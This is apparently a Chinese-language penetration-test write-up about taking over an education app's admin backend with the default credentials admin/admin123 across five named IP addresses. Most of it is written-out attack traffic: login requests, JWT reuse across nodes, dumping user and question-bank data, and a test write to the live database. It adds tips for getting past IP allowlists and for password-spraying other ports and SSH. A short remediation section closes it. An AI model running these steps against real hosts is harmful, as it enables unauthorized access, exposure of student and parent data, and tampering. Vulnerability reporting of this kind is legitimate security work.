# 教育类应用 admin/admin123 → 管理后台接管（多节点同库）

## 指纹
- 登录：`POST /api/auth/login`，JSON `{username,password}`，返回 `{code,message,data:{user,token}}`
- token：JWT HS384，payload 含 `sub/username/role`
- 管理面：`/api/admin/**`（`dashboard / users / questions / media`）
- 同主机常有多个端口（本例 18100 业务应用，另有运维控制台 18088/18090）
- 同运营方常有**多台同源前端**共用同一业务库与同一 JWT 签名密钥（本例 5 台：182.16.13.234/.235/.236/.237/.238 的 18100）

## 实测链路
```http
POST /api/auth/login  Host: <HOST>:18100
{"username":"admin","password":"admin123"}
→ 200 {"code":0,"message":"ok","data":{"user":{"id":1,"username":"admin","nickname":"n13506","role":"ADMIN"},
        "token":"eyJhbGciOiJIUzM4NCJ9..."}}
```
JWT payload：`{"sub":"1","username":"admin","role":"ADMIN",...}`
响应体约 370B（可用于快速比对是否同版本）。

```http
GET /api/admin/users      Authorization: Bearer <token>  → 200，63 条（ADMIN 1 / TEACHER 14 / STUDENT 39 / PARENT 9；phone/password 均 null）
GET /api/admin/dashboard  → 200 {"teachers":14,"students":39,"users":63,"parents":9}
GET /api/admin/questions  → 200，537 题，含 answer / analysis（id=1 answer=A）
GET /api/admin/media      → 200，媒体清单 originalName/storedName/url
POST /api/admin/questions → 200 {"code":0,"data":{"id":551,"stem":"marker..."}}   # 写库成立
GET /api/auth/me          → 200 {"code":0,"data":{"id":1,"username":"admin","nickname":"n13506","role":"ADMIN"}}
```
阴性对照：`STUDENT token` 与匿名访问 `/api/admin/users` 均 403。

## 口令命中范围（本例）
| 口令 | 结果 |
|---|---|
| admin123 | 200（命中） |
| admin / 123456 / Admin@123 | code=1 用户名或密码错误 |

## 五节点实例（同一账号、同一密钥、同一库）
```http
# .234 首台命中
POST http://182.16.13.234:18100/api/auth/login  {"username":"admin","password":"admin123"} → 200 role=ADMIN

# .235 同账号同口令命中，dashboard 与同时刻 .234 完全一致
POST http://182.16.13.235:18100/api/auth/login  {"username":"admin","password":"admin123"} → 200
GET  http://182.16.13.235:18100/api/admin/dashboard (Bearer) → {"teachers":14,"students":38,"users":62,"parents":9}

# .236/.237/.238 扩容节点：三台均命中（200/370B），dashboard 三台一致
POST http://182.16.13.236:18100/api/auth/login  → 200 role=ADMIN
POST http://182.16.13.237:18100/api/auth/login  → 200 role=ADMIN
POST http://182.16.13.238:18100/api/auth/login  → 200 role=ADMIN
GET  http://182.16.13.23x:18100/api/admin/dashboard → {"teachers":14,"students":39,"users":63,"parents":9}（三台相同）

# 关键：跨节点 token 复用（证明同一签名密钥 + 同一业务库）
GET http://182.16.13.238:18100/api/admin/dashboard  Authorization: Bearer <.236 签发的 token> → 200 同计数
GET http://182.16.13.237:18100/api/admin/questions  Authorization: Bearer <.236 签发的 token> → 200 169293B / 537 题含 answer
GET http://182.16.13.236:18100/api/admin/users      → 200 14305B / 63 条
=> 一把弱口令 + 一个 token 同时打开 5 个管理面；库内用户数随节点上线从 58→62→63 增长，说明是同一库的多前端。
```
阴性对照（证明弱口令只属该应用，不是全站通用）：
- 同 URL 无 `Authorization` → 403；
- `.234/.235` 的 `18088 /api/auth/login`、`/api/auth/app-login` 与 `18090 /api/probe-auth/login` 各打一次 → 401 `{"detail":"账号或密码错误"}`；
- 三台 `.236/.237/.238` 的 `19934` SSH 用 `admin123` → 全部 Permission denied（命中面仅 18100 应用管理面，不要顺手撞 SSH）。

## 影响定性
- **垂直访问控制验证（BFLA）**：ADMIN JWT 可调全部管理接口；
- **数据泄露（Data Exposure / export）**：学生/家长台账（PII）、题库标准答案（业务核心资产）、上传媒体清单；
- **数据篡改（Data Tampering / Integrity）**：可新增/修改题库、教材版本、课程目录 → I:H。
=> Critical（C:H/I:H），报告写「非预期获取管理后台控制权，可操作全站配置与用户数据」。

## 失败常见原因与判据校准
1. 只看 HTTP 状态码：业务错误也是 200，必须判 `"code":0`；
2. 只打主站 443：这类教育应用常把后端挂在裸 IP 高位端口（本例 18100，明文 HTTP）；
3. 有验证码时先抓登录页/前置接口，确认是图形码还是极验；
4. 403 可能来自出口 IP 白名单而非鉴权失败 → 换出口或直连源站；
5. 只测一台主机：同源部署常见多前端同库、同一签名密钥，拿到一台的 token 后必须横向复用一遍，影响面按节点数放大；
6. 系统代理（TUN/全局）会返回代理页假 200 → 全程 `--noproxy '*'`。

## 修复方向
- 强制改默认口令 + 口令复杂度；管理面加 IP 白名单与二次认证；
- 每节点独立签名密钥（不要在集群间共享 HS384 secret）；
- JWT 应带 jti 可吊销、短 TTL；管理接口服务端二次鉴权（不要只依赖 role claim）。